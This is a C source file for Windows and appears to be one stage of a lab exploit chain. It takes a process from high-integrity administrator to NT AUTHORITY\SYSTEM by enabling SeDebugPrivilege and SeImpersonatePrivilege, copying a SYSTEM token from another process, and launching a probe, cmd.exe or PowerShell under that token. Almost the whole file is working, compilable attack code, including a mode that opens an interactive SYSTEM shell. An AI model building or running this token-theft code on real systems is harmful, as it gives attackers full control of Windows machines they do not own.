#define _WIN32_WINNT 0x0601
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>

#if !defined(SYSTEM_MODE_POC) && !defined(SYSTEM_MODE_SHELL) && !defined(SYSTEM_MODE_PS)
#define SYSTEM_MODE_POC
#endif

#if (defined(SYSTEM_MODE_POC) + defined(SYSTEM_MODE_SHELL) + defined(SYSTEM_MODE_PS)) != 1
#error Define exactly one SYSTEM_MODE_POC, SYSTEM_MODE_SHELL, or SYSTEM_MODE_PS
#endif

#if defined(SYSTEM_MODE_POC)
#define RESULT_PATH L"C:\\Users\\Public\\ieaxi_system_probe.txt"
#define MODE_LABEL "system-poc"
#elif defined(SYSTEM_MODE_SHELL)
#define RESULT_PATH L"C:\\Users\\Public\\ieaxi_system_shell_probe.txt"
#define MODE_LABEL "system-shell"
#elif defined(SYSTEM_MODE_PS)
#define RESULT_PATH L"C:\\Users\\Public\\ieaxi_system_ps_probe.txt"
#define MODE_LABEL "system-ps"
#endif

#define TITLE_FILE L"C:\\Users\\Public\\ieaxi_lab_title.txt"
#define DEFAULT_TITLE L"FOR THE CHURCH <3"
#define TITLE_CAPACITY 129
#define INTERNAL_REPORT_SWITCH L"--internal-system-report"

static HANDLE result_file = INVALID_HANDLE_VALUE;

void *memset(void *destination, int value, SIZE_T count) {
    BYTE *bytes = (BYTE *)destination;
    SIZE_T index;
    for (index = 0; index < count; index++)
        bytes[index] = (BYTE)value;
    return destination;
}

static DWORD ascii_length(const char *value) {
    DWORD length = 0;
    while (value[length])
        length++;
    return length;
}

static void write_bytes(const char *value, DWORD length) {
    DWORD written;
    if (result_file != INVALID_HANDLE_VALUE)
        WriteFile(result_file, value, length, &written, NULL);
}

static void write_text(const char *value) {
    write_bytes(value, ascii_length(value));
}

static void write_u32(DWORD value) {
    char digits[16];
    DWORD count = 0;
    if (!value) {
        write_text("0");
        return;
    }
    while (value && count < sizeof(digits)) {
        digits[count++] = (char)('0' + value % 10);
        value /= 10;
    }
    while (count)
        write_bytes(&digits[--count], 1);
}

static void write_hex32(DWORD value) {
    static const char hex[] = "0123456789ABCDEF";
    char output[8];
    DWORD index;
    for (index = 0; index < 8; index++) {
        output[7 - index] = hex[value & 0xF];
        value >>= 4;
    }
    write_bytes(output, 8);
}

#if defined(SYSTEM_MODE_POC)
static void write_wide(LPCWSTR value, DWORD characters) {
    char output[256];
    int converted;
    if (!characters)
        return;
    if (characters > 255)
        characters = 255;
    converted = WideCharToMultiByte(CP_UTF8, 0, value, (int)characters,
        output, sizeof(output), NULL, NULL);
    if (converted > 0)
        write_bytes(output, (DWORD)converted);
}
#endif

static void line_u32(const char *name, DWORD value) {
    write_text(name);
    write_u32(value);
    write_text("\r\n");
}

static void line_hex(const char *name, DWORD value) {
    write_text(name);
    write_text("0x");
    write_hex32(value);
    write_text("\r\n");
}

static void debug_line(const char *message) {
    WCHAR path[MAX_PATH];
    DWORD length = GetTempPathW(MAX_PATH, path);
    HANDLE file;
    DWORD written;

    if (!length || length >= MAX_PATH - 20)
        return;
    lstrcatW(path, L"elevate_debug.txt");
    file = CreateFileW(path, FILE_APPEND_DATA,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return;
    WriteFile(file, message, ascii_length(message), &written, NULL);
    WriteFile(file, "\r\n", 2, &written, NULL);
    CloseHandle(file);
}

static void debug_error(const char *label, DWORD error) {
    char line[160];
    static const char hex[] = "0123456789ABCDEF";
    DWORD position = 0;
    DWORD index;

    while (*label && position < sizeof(line) - 12)
        line[position++] = *label++;
    line[position++] = '=';
    line[position++] = '0';
    line[position++] = 'x';
    for (index = 0; index < 8; index++)
        line[position++] = hex[(error >> ((7 - index) * 4)) & 0xF];
    line[position] = '\0';
    debug_line(line);
}

static BOOL open_result(DWORD creationDisposition) {
    result_file = CreateFileW(RESULT_PATH, GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, creationDisposition, FILE_ATTRIBUTE_NORMAL, NULL);
    return result_file != INVALID_HANDLE_VALUE;
}

static DWORD token_integrity_rid(HANDLE token) {
    BYTE buffer[256];
    DWORD needed = 0;
    TOKEN_MANDATORY_LABEL *label;
    UCHAR count;

    if (!GetTokenInformation(token, TokenIntegrityLevel, buffer,
            sizeof(buffer), &needed))
        return 0;
    label = (TOKEN_MANDATORY_LABEL *)buffer;
    count = *GetSidSubAuthorityCount(label->Label.Sid);
    if (!count)
        return 0;
    return *GetSidSubAuthority(label->Label.Sid, count - 1);
}

static BOOL token_is_system(HANDLE token) {
    BYTE tokenBuffer[512];
    BYTE systemSid[SECURITY_MAX_SID_SIZE];
    DWORD tokenSize = 0;
    DWORD sidSize = sizeof(systemSid);
    TOKEN_USER *user;

    if (!GetTokenInformation(token, TokenUser, tokenBuffer,
            sizeof(tokenBuffer), &tokenSize))
        return FALSE;
    if (!CreateWellKnownSid(WinLocalSystemSid, NULL, systemSid, &sidSize))
        return FALSE;
    user = (TOKEN_USER *)tokenBuffer;
    return EqualSid(user->User.Sid, systemSid);
}

static BOOL current_process_is_high_admin(void) {
    HANDLE token = NULL;
    BYTE adminSid[SECURITY_MAX_SID_SIZE];
    DWORD adminSidSize = sizeof(adminSid);
    BOOL isAdmin = FALSE;
    DWORD integrity;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token))
        return FALSE;
    integrity = token_integrity_rid(token);
    if (CreateWellKnownSid(WinBuiltinAdministratorsSid, NULL,
            adminSid, &adminSidSize))
        CheckTokenMembership(NULL, adminSid, &isAdmin);
    CloseHandle(token);
    return integrity >= SECURITY_MANDATORY_HIGH_RID && isAdmin;
}

static BOOL enable_privilege(LPCWSTR privilegeName) {
    HANDLE token = NULL;
    TOKEN_PRIVILEGES privileges;
    BOOL adjusted;
    DWORD error;

    if (!OpenProcessToken(GetCurrentProcess(),
            TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &token))
        return FALSE;
    if (!LookupPrivilegeValueW(NULL, privilegeName,
            &privileges.Privileges[0].Luid)) {
        CloseHandle(token);
        return FALSE;
    }
    privileges.PrivilegeCount = 1;
    privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    SetLastError(ERROR_SUCCESS);
    adjusted = AdjustTokenPrivileges(token, FALSE, &privileges,
        sizeof(privileges), NULL, NULL);
    error = GetLastError();
    CloseHandle(token);
    if (!adjusted || error == ERROR_NOT_ALL_ASSIGNED) {
        SetLastError(error ? error : ERROR_PRIVILEGE_NOT_HELD);
        return FALSE;
    }
    SetLastError(ERROR_SUCCESS);
    return TRUE;
}

static HANDLE find_system_primary_token(DWORD *sourcePid,
        DWORD *sourceSessionId) {
    HANDLE snapshot;
    PROCESSENTRY32W entry;
    HANDLE duplicated = NULL;
    DWORD duplicatedPid = 0;
    DWORD duplicatedSessionId = 0;
    DWORD activeSessionId = WTSGetActiveConsoleSessionId();

    snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        return NULL;
    ZeroMemory(&entry, sizeof(entry));
    entry.dwSize = sizeof(entry);
    if (!Process32FirstW(snapshot, &entry)) {
        CloseHandle(snapshot);
        return NULL;
    }
    do {
        HANDLE process;
        HANDLE token = NULL;
        DWORD appContainer = 0;
        DWORD returned = 0;
        DWORD tokenSessionId = 0;
        HANDLE candidate = NULL;

        if (entry.th32ProcessID <= 4 ||
                entry.th32ProcessID == GetCurrentProcessId())
            continue;
        process = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE,
            entry.th32ProcessID);
        if (!process)
            continue;
        if (OpenProcessToken(process, TOKEN_QUERY | TOKEN_DUPLICATE, &token) &&
                token_is_system(token) && !IsTokenRestricted(token) &&
                GetTokenInformation(token, TokenIsAppContainer, &appContainer,
                    sizeof(appContainer), &returned) && !appContainer &&
                GetTokenInformation(token, TokenSessionId, &tokenSessionId,
                    sizeof(tokenSessionId), &returned) &&
                DuplicateTokenEx(token, MAXIMUM_ALLOWED, NULL,
                    SecurityImpersonation, TokenPrimary, &candidate)) {
            if (tokenSessionId == activeSessionId) {
                if (duplicated)
                    CloseHandle(duplicated);
                duplicated = candidate;
                duplicatedPid = entry.th32ProcessID;
                duplicatedSessionId = tokenSessionId;
                candidate = NULL;
                CloseHandle(token);
                CloseHandle(process);
                break;
            }
            if (!duplicated) {
                duplicated = candidate;
                duplicatedPid = entry.th32ProcessID;
                duplicatedSessionId = tokenSessionId;
                candidate = NULL;
            }
            if (candidate)
                CloseHandle(candidate);
            CloseHandle(token);
            CloseHandle(process);
            continue;
        }
        if (token)
            CloseHandle(token);
        CloseHandle(process);
    } while (Process32NextW(snapshot, &entry));
    CloseHandle(snapshot);
    if (!duplicated) {
        SetLastError(ERROR_NOT_FOUND);
    } else {
        *sourcePid = duplicatedPid;
        *sourceSessionId = duplicatedSessionId;
    }
    return duplicated;
}

#if !defined(SYSTEM_MODE_POC)
static void load_title(WCHAR *title, DWORD capacity) {
    HANDLE file;
    DWORD bytesRead = 0;
    DWORD characters;

    lstrcpynW(title, DEFAULT_TITLE, (int)capacity);
    file = CreateFileW(TITLE_FILE, GENERIC_READ,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return;
    if (!ReadFile(file, title, (capacity - 1) * sizeof(WCHAR),
            &bytesRead, NULL) || bytesRead % sizeof(WCHAR)) {
        CloseHandle(file);
        lstrcpynW(title, DEFAULT_TITLE, (int)capacity);
        return;
    }
    CloseHandle(file);
    characters = bytesRead / sizeof(WCHAR);
    title[characters] = L'\0';
    if (!characters)
        lstrcpynW(title, DEFAULT_TITLE, (int)capacity);
}
#endif

#if defined(SYSTEM_MODE_POC)
static BOOL command_line_has_internal_switch(void) {
    LPCWSTR commandLine = GetCommandLineW();
    LPCWSTR needle = INTERNAL_REPORT_SWITCH;
    while (*commandLine) {
        LPCWSTR left = commandLine;
        LPCWSTR right = needle;
        while (*left && *right && *left == *right) {
            left++;
            right++;
        }
        if (!*right)
            return TRUE;
        commandLine++;
    }
    return FALSE;
}

static void dump_privileges(HANDLE token) {
    BYTE *buffer;
    DWORD needed = 0;
    TOKEN_PRIVILEGES *privileges;
    DWORD index;

    GetTokenInformation(token, TokenPrivileges, NULL, 0, &needed);
    if (!needed)
        return;
    buffer = (BYTE *)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, needed);
    if (!buffer)
        return;
    if (!GetTokenInformation(token, TokenPrivileges, buffer,
            needed, &needed)) {
        HeapFree(GetProcessHeap(), 0, buffer);
        return;
    }
    privileges = (TOKEN_PRIVILEGES *)buffer;
    write_text("Privileges:\r\n");
    for (index = 0; index < privileges->PrivilegeCount; index++) {
        WCHAR name[128];
        DWORD nameLength = 128;
        write_text("  ");
        if (LookupPrivilegeNameW(NULL, &privileges->Privileges[index].Luid,
                name, &nameLength))
            write_wide(name, nameLength);
        else
            write_text("(unknown)");
        write_text(" attributes=0x");
        write_hex32(privileges->Privileges[index].Attributes);
        write_text("\r\n");
    }
    HeapFree(GetProcessHeap(), 0, buffer);
}

static void write_current_system_report(void) {
    HANDLE token = NULL;
    TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;
    DWORD returned = 0;
    DWORD sessionId = 0;
    BOOL system;

    if (!open_result(CREATE_ALWAYS))
        return;
    line_u32("Pid=", GetCurrentProcessId());
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        line_u32("OpenProcessTokenError=", GetLastError());
        CloseHandle(result_file);
        return;
    }
    system = token_is_system(token);
    write_text("Account=");
    write_text(system ? "NT AUTHORITY\\SYSTEM\r\n" : "NOT_SYSTEM\r\n");
    write_text("SystemSid=");
    write_text(system ? "YES\r\n" : "NO\r\n");
    if (GetTokenInformation(token, TokenElevationType, &elevationType,
            sizeof(elevationType), &returned))
        line_u32("ElevationType=", (DWORD)elevationType);
    if (GetTokenInformation(token, TokenSessionId, &sessionId,
            sizeof(sessionId), &returned))
        line_u32("SessionId=", sessionId);
    line_u32("IntegrityRid=", token_integrity_rid(token));
    dump_privileges(token);
    CloseHandle(token);
    CloseHandle(result_file);
    result_file = INVALID_HANDLE_VALUE;
}
#endif

static void write_stage_failure(const char *stage, DWORD error) {
    if (!open_result(CREATE_ALWAYS))
        return;
    write_text("Mode=" MODE_LABEL "\r\n");
    write_text("SystemSid=NO\r\n");
    write_text("FailedStage=");
    write_text(stage);
    write_text("\r\n");
    line_hex("Win32Error=", error);
    CloseHandle(result_file);
    result_file = INVALID_HANDLE_VALUE;
}

#if defined(SYSTEM_MODE_POC)
static BOOL start_system_report(HANDLE systemToken, DWORD *childPid) {
    WCHAR application[MAX_PATH];
    WCHAR commandLine[MAX_PATH + 64];
    STARTUPINFOW startup;
    PROCESS_INFORMATION process;
    DWORD length;
    DWORD waitResult;

    length = GetModuleFileNameW(NULL, application, MAX_PATH);
    if (!length || length >= MAX_PATH)
        return FALSE;
    lstrcpyW(commandLine, L"\"");
    lstrcatW(commandLine, application);
    lstrcatW(commandLine, L"\" " INTERNAL_REPORT_SWITCH);
    ZeroMemory(&startup, sizeof(startup));
    ZeroMemory(&process, sizeof(process));
    startup.cb = sizeof(startup);
    if (!CreateProcessWithTokenW(systemToken, 0, application, commandLine,
            CREATE_NO_WINDOW, NULL, NULL, &startup, &process))
        return FALSE;
    *childPid = process.dwProcessId;
    waitResult = WaitForSingleObject(process.hProcess, 10000);
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    if (waitResult != WAIT_OBJECT_0) {
        SetLastError(waitResult == WAIT_TIMEOUT ? ERROR_TIMEOUT : GetLastError());
        return FALSE;
    }
    return TRUE;
}
#else

static BOOL start_system_console(HANDLE systemToken, DWORD *childPid,
        BOOL powershell) {
    static const WCHAR cmdSuffix[] = L"\\cmd.exe";
    static const WCHAR cmdLineTemplate[] = L"cmd.exe /K";
    static const WCHAR psSuffix[] =
        L"\\WindowsPowerShell\\v1.0\\powershell.exe";
    static const WCHAR psLineTemplate[] = L"powershell.exe -NoLogo -NoExit -Command "
        L"\"$Host.UI.RawUI.WindowTitle="
        L"[Environment]::GetEnvironmentVariable('IEAXI_LAB_TITLE')\"";
    STARTUPINFOW startup;
    PROCESS_INFORMATION process;
    WCHAR desktop[] = L"winsta0\\default";
    WCHAR title[TITLE_CAPACITY];
    WCHAR systemDirectory[MAX_PATH];
    WCHAR application[MAX_PATH];
    WCHAR commandLine[512];
    LPCWSTR suffix;
    LPCWSTR commandLineTemplate;
    HANDLE childToken = NULL;
    BOOL created;
    DWORD directoryLength;
    DWORD firstError;

    suffix = powershell ? psSuffix : cmdSuffix;
    commandLineTemplate = powershell ? psLineTemplate : cmdLineTemplate;
    directoryLength = GetSystemDirectoryW(systemDirectory, MAX_PATH);
    if (!directoryLength || directoryLength >= MAX_PATH ||
            directoryLength + (DWORD)lstrlenW(suffix) >= MAX_PATH) {
        SetLastError(directoryLength >= MAX_PATH ? ERROR_INSUFFICIENT_BUFFER :
            GetLastError());
        return FALSE;
    }
    lstrcpyW(application, systemDirectory);
    lstrcatW(application, suffix);
    lstrcpynW(commandLine, commandLineTemplate,
        (int)(sizeof(commandLine) / sizeof(commandLine[0])));

    load_title(title, TITLE_CAPACITY);
    SetEnvironmentVariableW(L"IEAXI_LAB_TITLE", title);
    ZeroMemory(&startup, sizeof(startup));
    ZeroMemory(&process, sizeof(process));
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_SHOW;
    startup.lpDesktop = desktop;
    startup.lpTitle = title;
    created = CreateProcessWithTokenW(systemToken, 0,
        application, commandLine, CREATE_NEW_CONSOLE, NULL, systemDirectory,
        &startup, &process);
    if (!created && GetLastError() == ERROR_DIRECTORY) {
        firstError = GetLastError();
        debug_error("System:CreateProcessInitialDirectory", firstError);
        write_text("InitialCreateProcessError=0x");
        write_hex32(firstError);
        write_text("\r\nCreateProcessRetry=NULL_CURRENT_DIRECTORY\r\n");
        ZeroMemory(&process, sizeof(process));
        lstrcpynW(commandLine, commandLineTemplate,
            (int)(sizeof(commandLine) / sizeof(commandLine[0])));
        created = CreateProcessWithTokenW(systemToken, 0,
            application, commandLine, CREATE_NEW_CONSOLE, NULL, NULL, &startup,
        &process);
    }
    if (!created)
        return FALSE;
    *childPid = process.dwProcessId;
    line_u32(powershell ? "PowerShellPid=" : "CmdPid=", process.dwProcessId);
    if (OpenProcessToken(process.hProcess, TOKEN_QUERY, &childToken)) {
        write_text("ChildSystemSid=");
        write_text(token_is_system(childToken) ? "YES\r\n" : "NO\r\n");
        line_u32("ChildIntegrityRid=", token_integrity_rid(childToken));
        CloseHandle(childToken);
    } else {
        line_u32("ChildTokenQueryError=", GetLastError());
    }
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    return TRUE;
}
#endif

void entry(void) {
    HANDLE systemToken = NULL;
    DWORD sourcePid = 0;
    DWORD sourceSessionId = 0;
    DWORD childPid = 0;
    DWORD error;
    BOOL started;

#if defined(SYSTEM_MODE_POC)
    if (command_line_has_internal_switch()) {
        write_current_system_report();
        ExitProcess(0);
    }
#endif

    debug_line("[system 1/4] Verifying the High-integrity administrator stage...");
    if (!current_process_is_high_admin()) {
        debug_line("[system] Refusing: the intermediate process is not High administrator.");
        write_stage_failure("verify-high-admin", ERROR_ACCESS_DENIED);
        ExitProcess(ERROR_ACCESS_DENIED);
    }

    debug_line("[system 2/4] Enabling SeDebugPrivilege and SeImpersonatePrivilege...");
    if (!enable_privilege(L"SeDebugPrivilege")) {
        error = GetLastError();
        debug_error("System:EnableSeDebug", error);
        write_stage_failure("enable-SeDebugPrivilege", error);
        ExitProcess(error);
    }
    debug_error("System:EnableSeDebug", ERROR_SUCCESS);
    if (!enable_privilege(L"SeImpersonatePrivilege")) {
        error = GetLastError();
        debug_error("System:EnableSeImpersonate", error);
        write_stage_failure("enable-SeImpersonatePrivilege", error);
        ExitProcess(error);
    }
    debug_error("System:EnableSeImpersonate", ERROR_SUCCESS);

    debug_line("[system 3/4] Locating and duplicating an accessible S-1-5-18 token...");
    systemToken = find_system_primary_token(&sourcePid, &sourceSessionId);
    if (!systemToken) {
        error = GetLastError();
        debug_error("System:DuplicateToken", error);
        write_stage_failure("duplicate-SYSTEM-token", error);
        ExitProcess(error);
    }
    debug_error("System:DuplicateToken", ERROR_SUCCESS);

    debug_line("[system 4/4] Starting the fixed payload with the verified SYSTEM token...");
#if defined(SYSTEM_MODE_POC)
    started = start_system_report(systemToken, &childPid);
#else
    if (!open_result(CREATE_ALWAYS)) {
        error = GetLastError();
        CloseHandle(systemToken);
        ExitProcess(error);
    }
    write_text("Mode=" MODE_LABEL "\r\n");
    line_u32("SystemSourcePid=", sourcePid);
    line_u32("SystemSourceSessionId=", sourceSessionId);
    write_text("SourceSystemSid=YES\r\n");
#if defined(SYSTEM_MODE_SHELL)
    started = start_system_console(systemToken, &childPid, FALSE);
#else
    started = start_system_console(systemToken, &childPid, TRUE);
#endif
#endif
    if (!started) {
        error = GetLastError();
        debug_error("System:CreateProcessWithToken", error);
#if defined(SYSTEM_MODE_POC)
        write_stage_failure("CreateProcessWithTokenW", error);
#else
        write_text("CreateProcess=failed\r\n");
        line_hex("Win32Error=", error);
#endif
    } else {
        debug_error("System:CreateProcessWithToken", ERROR_SUCCESS);
#if !defined(SYSTEM_MODE_POC)
        write_text("CreateProcess=success\r\n");
#endif
    }
#if !defined(SYSTEM_MODE_POC)
    if (result_file != INVALID_HANDLE_VALUE) {
        CloseHandle(result_file);
        result_file = INVALID_HANDLE_VALUE;
    }
#endif
    CloseHandle(systemToken);
    debug_line(started ? "[system done] SYSTEM stage completed."
        : "[system failed] SYSTEM stage did not complete.");
    ExitProcess(started ? 0 : error);
}
